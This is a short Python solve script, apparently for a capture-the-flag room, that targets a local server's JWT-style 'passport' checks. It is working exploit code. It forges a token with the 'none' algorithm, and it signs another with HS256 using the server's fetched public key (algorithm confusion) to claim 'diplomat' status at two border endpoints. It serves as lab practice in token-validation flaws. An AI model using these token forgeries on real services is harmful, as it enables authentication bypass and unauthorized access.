"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import base64
import hashlib
import hmac
import json
import sys

import requests

BASE = sys.argv[1]


def b64(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def passport(kind, key=None):
    body = b64(json.dumps({"alg": kind}).encode()) + "." + b64(json.dumps({"name": "Me", "status": "diplomat"}).encode())
    return body + "." + (b64(hmac.new(key, body.encode(), hashlib.sha256).digest()) if key else "")


key = requests.get(BASE + "/key.pem", timeout=10).content
print(requests.post(BASE + "/api/border/ostra", json={"passport": passport("none")}, timeout=10).text)
print(requests.post(BASE + "/api/border/velm", json={"passport": passport("HS256", key)}, timeout=10).text)
